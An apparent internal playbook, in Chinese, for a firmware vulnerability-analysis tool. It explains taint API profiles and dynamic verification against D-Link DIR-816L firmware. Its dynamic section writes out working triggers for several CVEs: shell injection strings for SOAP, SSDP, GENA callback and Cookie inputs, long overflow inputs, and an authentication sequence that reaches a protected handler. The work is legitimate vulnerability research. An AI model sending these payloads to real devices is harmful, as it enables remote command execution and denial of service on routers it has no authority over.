# API profile 装配 & 动态触发验证 Playbook

日期：2026-12-24。适用：Mango 静态 Study + per-firmware API profile + 2.06.B01 本次
动态验证经验的复用。核心原则：**engine 不写死厂商名/地址，固件事实进 data profile。**

## 1. 为什么需要 profile

通用盲测在 DIR-816L 2.06.B01 上只得到 5/8 函数级覆盖；漏的 3 个：

- `authenticationcgi_main`：输入是通过 `sobj_get_string` 返回，不是标准 `getenv`
- `scandir_main`：query 解析结果是 `sub_412D44` 返回的 SOBJ 数组
- `fileaccess.cgi` `sub_40F700`：`HTTP_COOKIE` 先写进 data object 字段，再经
  函数指针表到 `sub_404B44` → `upnpc` → `system`

这三个对应两类 profile 事实：

1. `return_sources`：厂商 request getter
2. `object_dispatch_chains`：人工核验后的 object-field/function-table witness

## 2. profile 放哪里 / 怎么选

- 文件：`data/<vendor>-<model>-api-profile.json`
- 在 study config 的 `flow_api_profile` 指向它（例：`config.dlink206.json`）
- 无 profile 的 study 才是“盲测配置”；有 profile 后应称为“profile-assisted”，
  不能拿来冒充 blind recall
- `object_dispatch_chains` 的记录绑定 function 名或地址；engine 只按名称/地址匹配

## 3. return_sources 的装配步骤

1. 在 `study` 的 unresolved/review 结果里找到 source 名字；看它是否是一个
   **参数/HTTP getter**（内部读到 `getenv`、parser 结果或 SOBJ）
2. 在 IDA 看该 getter 的返回值：是否把请求值 `strdup`/写入 SOBJ 再返回
3. 手工用 `flow` / `study` 对这个函数验证，确认加 source 后 keep 会上升
4. 只把 getter 名加进 profile 的 `return_sources`：

```json
{
  "schema": "fwmap-inspired-api-profile/1",
  "return_sources": ["<request getter func name>"]
}
```

D-Link 实例：`sobj_get_string`、`sub_412D44`。这些名字必须留在 profile 中，
不能写进 `statement_taint.py` 的全局 RETURN_SOURCES（全局会影响其它固件/AC15/AC20）。

## 4. object_dispatch_chains 的装配步骤（人工 reviewed witness）

场景：同一请求值要依次经过

```text
getenv(source)
 → handler 里的 *args 对象字段写入
 → dispatcher 用索引查函数表
 → target handler 再读同一对象字段
 → 危险 sink
```

装配步骤：

1. 从 `study` keep/queue 找到至少一段。例：`build_DirectServer_arg` 已有
   `HTTP_COOKIE → strcpy(a1[7]+4)` keep1
2. 确认字段：`v6 = a1[7]`，`strcpy(v6+4, ...)`；`a1[5]=26`（dispatch index）
3. 找 dispatcher：`muchiii_db_get_data(...,26,v5)` → `off_433014[26]` →
   `sub_404B44`；用 IDA data/xrefs 或手工读内存确认表项
4. 在 target 里确认同一字段：`v2 = *(a2+28) == a2[7]`，`v2+4` 进入
   `sprintf("upnpc ... -c %s -m %s",...)` → `system`
5. 写入 profile（placeholder 见 `data/api-profile.template.json`）：
   - `function`/`address`：study 的 root handler
   - `source`: api/kind/source_param
   - `sink`: api/arguments/argument_index/via/sink_category
   - `sink_verified: true`：只有人工核验后才填 true
   - `path`: 至少包含 object_field_write → function_table_dispatch →
     object_field_alias → command_sink 4 步
6. 跑：
   ```powershell
   python -X utf8 agent.py --config runs\...\config.dlink206.json study <file> `
     --address <root> --chain-engine auto --run-dir runs\...\study-...-witness
   ```
   检查 `keep.json` / `dynamic-queue.json` / `report.json`。
7. 用**同一个** study、不加载 profile 的 blind config 再跑一次，确认它仍是
   unresolved；把两次差异写入覆盖矩阵。不要把 profile 结果计入 blind。

引擎侧只有 `mango/analysis/object_dispatch_taint.py` 与
`study_pipeline.ctree_chains()` 的 merge；它无任何固件名、地址、表名。

## 5. 这个 witness 的能力边界

- ✅ profile→chain 的通用消费机制；换 firmware 只需写 data
- ✅ 保留 `dispatch_path` / `reviewed_witness`，可与自动 engine chain 区分
- ❌ 不是自动 pointer-field 推导；手工/IDA 事实仍然是必需的
- 改进方向：把上面 1–5 的步骤替换为一个“表项 xref→field offset→caller
  argument flow”的自动 solver，然后用 reviewed witness 做 grader

## 6. 动态触发级验证 SOP（这次实际验证成功的步骤）

### 6.1 前置

- `httpd` 正常运行，端口与服务 (80/8181/49152/1900)
- 用 `strace -f -p 11272 -s 120 -o trace` 看 `SIGSEGV`/`WCOREDUMP`
- 一次请求后 HTTP 可能已经回 200/412/500，但进程稍后才 SIGSEGV；**不能只看
  HTTP status**，一定看 strace child 的 signal/wait4
- 长 param 可能被 httpd 4KB 请求缓冲截断；一定用 raw socket，并比较响应/child crash

### 6.2 SOAP（CVE-2025-9727 命令注入）

`/soap.cgi?service=` 后面插入 shell 元字符。因为 `fopen("/var/run/<service>_<pid>.sh")`
必须成功，**service 里不能有 `/`**；用 `${IFS}` 代替空格：
`service=;echo${IFS}SOAP_PWNED>soap_pwned;`

httpd 的 cwd 是 `/var/htdocs/upnp/LAN-1`；marker 写在那里。HTTP response 500
不要慌，看文件是否创建。

### 6.3 SOAPAction 溢出（CVE-2025-13191）

给 `SOAPAction` 的 `#` 后面 600 个 A，strace child 看到 SIGSEGV+core。
`soapcgi_main → sub_40E504` 的 `sprintf(v7[260], "%s/%s",..., action)`。

### 6.4 GENA 溢出（CVE-2025-13189）

`UNSUBSCRIBE /gena.cgi?service=<600A>` + `SID: abc`；child 会先输出 412 再 SIGSEGV。
`sub_40F054` 的 `char v4[512]` sprintf。直连 qemu CGI 也能复现（返回 -11）。

### 6.5 GENA CALLBACK 注入（CVE-2026-151771）

SUBSCRIBE 的 `CALLBACK: <http://x;touch${IFS}gena_pwn;#/>`：generated shell
script 用未加引号的 callback host; 命令被 timer 执行，在 cwd 生成 marker。
需要正常 `service=WANIPConn1 | WANIPConnection...` 与 NT/TIMEOUT 头。

### 6.6 scandir（CVE-2025-13190，需 portal session）

1. `/dws/api/Login` HMAC-MD5 拿到 uid
2. POST `/session.cgi`（该路径映射到 `sessioncgi_main`）带
   `Cookie: uid=<uid>`，body：

   ```
   REPORT_METHOD=xml&ACTION=login_plaintext&USER=Admin&PASSWD=&CAPTCHA=
   ```

   得到 `<RESULT>SUCCESS</RESULT>` 与 AUTHORIZED_GROUP 0。
   缺 `REPORT_METHOD=xml` 或缺 Referer 会走失败/500 分支。
3. GET `/portal/__ajax_explorer.sgi?action=mnt&path=/some/path&where=/mount/point&en=<500A>`
   → strace SIGSEGV/core。
4. 未做 session 时同 URL 返回 `No Authentication!!`，这是对照。

### 6.7 SSDP（CVE-2025-7836）

UDP 发到 239.255.255.250:1900，`ST: uuid:;echo${IFS}SSDP_PWNED>/var/run/ssdp_pwn2;#`。
strace child 会显示：

```text
/bin/sh -c "/etc/scripts/upnp/M-SEARCH.sh uuid 192.168.0.1:55801 LAN-1 uuid:;echo${IFS}...;# &"
```

`uuid:` 分支的 `%s uuid %s:%s %s %s &` 第 5 个 `%s` 吃 HTTP_ST → shell 注入。
普通 `ST: upnp:rootdevice` 只会 200 正常响应。
`HTTP_ST`/`REMOTE_ADDR`/`REMOTE_PORT`/`SERVER_ID` 是 httpd 传的 CGI env；
用 `strace -v` 查看子进程 env。

### 6.8 fileaccess（CVE-2026-147590）harness 说明

`gdb` 符号化先前已知：blocked in `libpthread __pthread_wait_for_restart_signal`。
为走到 system，曾临时给 `sub_40C718` `jr ra;nop`、libpthread pthread_create
返回 0，并 `xmldbc -s /runtime/webaccess/wanip 1.2.3.4`；之后：
- 正常 Cookie → 无 marker
- Cookie `;touch /var/run/dws_pwn_marker;#` → marker
- Cookie `;echo PWNED;#` → HTTP body 两行 PWNED

这些文件已从备份恢复。它是 harness-assisted，不能冒充原版动态。

## 7. 下次遇同类固件的执行顺序

1. `scan` → `batch` / `study`（blind，不加载 profile）
2. 对照 CVE：算 blind 命中；漏项看 source 类型
3. 如果漏因是 vendor getter → 做 `return_sources` profile
4. 如果漏因是数据对象/函数表 → 先人工确认 flow，登记 `object_dispatch_chains`
5. 重新 study，保留 before/after；分母/分母口径写进覆盖矩阵
6. 动态先确认 handler 可达；再逐 CVE 构造触发 payload + strace 查 SIGSEGV/core
7. 未认证 web handler 先找登录/Session；注意 `/web/session.cgi` 实际 HTTP 路径、
   `REPORT_METHOD=xml`、Referer、captcha；用未认证的 `No Authentication!!` 做对照
8. 所有 “handler reach” 不等于 “trigger”；报告里必须分两列
9. 只把成功的触发写进覆盖矩阵；harness-assisted 也标出来

## 8. 参考模板

- `data/api-profile.template.json`
- `data/dlink-dir816l-api-profile.json`（真实例：return_sources + object_dispatch_chains）
- `mango/analysis/object_dispatch_taint.py`（通用消费 + 校验）
- `tests/test_object_dispatch_taint.py`（合成 witness 测试）
- `data/dynamic-trigger-recipes/*.json`（统一动态触发配方目录：28 条；AC18 10 条、
  Edimax 6 条、DIR-816L 2.06 6 条、R32 3 条、LN1400/M32/DIR-816L 2.5.3 各 1 条）
- `mango/dynamic/trigger_recipes.py`（目录加载/校验、按 handler/source 查询、
  可执行 recipe 选择）

配方查询：

```powershell
python -X utf8 -m mango.dynamic.trigger_recipes
python -X utf8 -m mango.dynamic.trigger_recipes soapcgi_main
```

`dynamic_planner._refresh` / `decide` 会把 `dynamic_queue` 的 handler/
source_param 自动匹配到 recipe，写入 dyn action 的 `recipe_hints` 和
planner.json 的步骤记录；有 hint 时自动传 `use_recipes=True`。
`dynamic_runner` 会用带 `request.executable=true` 的 recipe 覆盖 target、
注入 auth 和 pre-requests（28 条全部可自动消费：普通 builder 20、raw_http 6、
raw_udp 1、raw_lua 1），CLI 也可显式用 `agent.py dyn ... --use-recipes`。
SOAP/GENA/scandir/multipart 走 raw_http，SSDP 走 raw_udp，LN1400 走 raw_lua。
recipe hint /
dry-run 只生成请求，**不是动态证据**；仍需实际执行和 strace/marker 验证。
